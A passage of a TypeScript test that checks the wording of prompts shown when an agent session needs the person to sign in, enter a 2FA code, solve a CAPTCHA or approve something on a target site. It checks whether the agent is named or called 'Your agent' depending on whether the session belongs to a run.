  const asks: AgentSession = { ...session, request };
  // An app's or a token's agent by its name; a run's as the person's own agent.
  assert.equal(requestWants(asks, null), `${session.agent_name} wants you to sign in on ${session.target}`);
  const run = { id: 'ru-1', task: 'Renew the licence' } as unknown as Parameters<typeof requestWants>[1];
  assert.equal(requestWants(asks, run), `Your agent wants you to sign in on ${session.target}`);
  for (const [kind, words] of [
    ['2fa', 'wants you to enter a code on'],
    ['captcha', 'wants you to solve a CAPTCHA on'],
    ['approval', 'wants you to approve something on'],
    ['other', 'wants your help on'],
  ] as const) {
    assert.equal(requestWants({ ...asks, request: { ...request, kind } }, run), `Your agent ${words} ${session.target}`);
  }
});
